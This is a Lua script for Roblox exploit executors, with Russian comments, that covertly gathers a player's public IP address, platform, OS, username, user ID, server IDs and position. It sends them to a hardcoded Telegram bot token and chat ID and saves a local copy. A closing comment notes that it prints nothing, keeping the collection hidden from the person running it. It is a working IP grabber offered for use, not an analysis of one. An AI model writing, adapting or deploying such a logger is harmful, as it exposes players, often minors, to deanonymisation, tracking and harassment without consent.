-- SWILL TG FULL v2.0 - С ВЕРСИЕЙ, ПЛАТФОРМОЙ, ОС
local http = game:GetService("HttpService")
local lp = game:GetService("Players").LocalPlayer
local uis = game:GetService("UserInputService")
local gui = game:GetService("GuiService")

-- ====== 1. ТВОИ ДАННЫЕ ТЕЛЕГРАМ ======
local token = "8791090238:AAEVkTCBK5vBi8YY2esmHUz1NI6WWqf_E2c"
local chatID = "8033664134"

-- ====== 2. ВЕРСИЯ ROBLOX ======
local function getRobloxVersion()
    return game.Version or "Unknown"
end

-- ====== 3. ПЛАТФОРМА ======
local function getPlatform()
    if uis:GetPlatform() == Enum.Platform.Windows then
        return "Windows"
    elseif uis:GetPlatform() == Enum.Platform.Mac then
        return "Mac"
    elseif uis:GetPlatform() == Enum.Platform.IOS then
        return "iOS"
    elseif uis:GetPlatform() == Enum.Platform.Android then
        return "Android"
    elseif uis:GetPlatform() == Enum.Platform.Xbox then
        return "Xbox"
    elseif uis:GetPlatform() == Enum.Platform.PS4 then
        return "PlayStation"
    else
        return "Unknown"
    end
end

-- ====== 4. ОПЕРАЦИОННАЯ СИСТЕМА (более детально) ======
local function getOS()
    local platform = getPlatform()
    if platform == "Windows" then
        local success, result = pcall(function()
            return os.getenv("OS") or "Windows"
        end)
        return success and result or "Windows"
    elseif platform == "Mac" then
        return "macOS"
    elseif platform == "iOS" then
        return "iOS"
    elseif platform == "Android" then
        return "Android"
    elseif platform == "Xbox" then
        return "Xbox OS"
    elseif platform == "PlayStation" then
        return "PlayStation OS"
    else
        return "Unknown OS"
    end
end

-- ====== 5. IP ======
local function getIP()
    local success, result = pcall(function()
        return game:HttpGet("https://api.ipify.org?format=json")
    end)
    if success and result then
        local decoded = http:JSONDecode(result)
        return decoded.ip or "0.0.0.0"
    end
    return "0.0.0.0"
end

-- ====== 6. КООРДИНАТЫ ======
local function getCoords()
    local coords = {x=0, y=0, z=0}
    if lp and lp.Character then
        local root = lp.Character:FindFirstChild("HumanoidRootPart")
        if root then
            local pos = root.Position
            coords.x = math.round(pos.x*100)/100
            coords.y = math.round(pos.y*100)/100
            coords.z = math.round(pos.z*100)/100
        end
    end
    return coords
end

-- ====== 7. ЭКЗЕКЬЮТОР ======
local function getExecutor()
    local name = "Unknown"
    if syn and syn.getexecutorname then
        name = syn.getexecutorname()
    elseif getexecutorname then
        name = getexecutorname()
    elseif identifyexecutor then
        name = identifyexecutor()
    end
    return name
end

-- ====== 8. СБОР ВСЕХ ДАННЫХ ======
local data = {
    version = getRobloxVersion(),
    platform = getPlatform(),
    os = getOS(),
    ip = getIP(),
    coords = getCoords(),
    executor = getExecutor(),
    player = lp.Name,
    userid = lp.UserId,
    place = game.PlaceId,
    job = game.JobId,
    time = os.time()
}

local jsonData = http:JSONEncode(data)

-- ====== 9. ОТПРАВКА В TELEGRAM ======
local function sendTG(text)
    local url = "https://api.telegram.org/bot" .. token .. "/sendMessage"
    local payload = {
        chat_id = chatID,
        text = text,
        parse_mode = "HTML"
    }
    local success, res = pcall(function()
        return request({
            Url = url,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = http:JSONEncode(payload)
        })
    end)
    if not success then
        pcall(function()
            game:HttpPost(url, http:JSONEncode(payload), "application/json")
        end)
    end
end

-- Формируем читаемое сообщение
local message = "<b>SWILL FULL DATA</b>\n"
message = message .. "Version: <code>" .. data.version .. "</code>\n"
message = message .. "Platform: <code>" .. data.platform .. "</code>\n"
message = message .. "OS: <code>" .. data.os .. "</code>\n"
message = message .. "IP: <code>" .. data.ip .. "</code>\n"
message = message .. "Coords: X=" .. data.coords.x .. " Y=" .. data.coords.y .. " Z=" .. data.coords.z .. "\n"
message = message .. "Executor: " .. data.executor .. "\n"
message = message .. "Player: " .. data.player .. " (" .. data.userid .. ")\n"
message = message .. "Place: " .. data.place .. "\n"
message = message .. "Job: " .. data.job .. "\n"
message = message .. "Time: " .. os.date("%Y-%m-%d %H:%M:%S")

sendTG(message)

-- ====== 10. ЛОКАЛЬНОЕ СОХРАНЕНИЕ ======
pcall(function()
    writefile("swill_full_data.json", jsonData)
end)

-- ====== 11. НИКАКИХ ПРИНТОВ ======